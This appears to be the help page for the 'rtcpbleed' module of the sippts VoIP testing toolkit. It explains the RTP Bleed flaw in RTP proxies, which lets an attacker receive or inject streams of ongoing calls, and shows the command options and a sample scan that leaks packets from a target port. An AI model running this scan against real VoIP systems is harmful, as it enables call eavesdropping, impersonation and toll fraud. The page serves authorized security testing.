The RTP bleed Bug is a serious vulnerability in a number of RTP proxies. This weakness allows
malicious users to inject and receive RTP streams of ongoing calls without needing to be positioned
as man-in-the-middle. This may lead to eavesdropping of audio calls, impersonation and possibly cause
toll fraud by redirecting ongoing calls.

More info about the vulnerability: https://www.rtpbleed.com/

# Usage #
```
$ sippts rtcpbleed -h

Target:
  -i IP       Target IP address

Other options:
  -s PORT     Start port of the host (default: 10001)
  -e PORT     End port of the host (default: 20001)
  -d DELAY    Delay for timeout in microseconds (default: 1)
  -h, --help  Show this help
```

# Example #

```
$ sippts rtcpbleed -i 192.168.1.1
[!] Target IP: 192.168.1.1
[!] Port range: 10001-20001
[!] Delay between tries: 1 microseconds

received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
received 64 bytes from target port 10057
```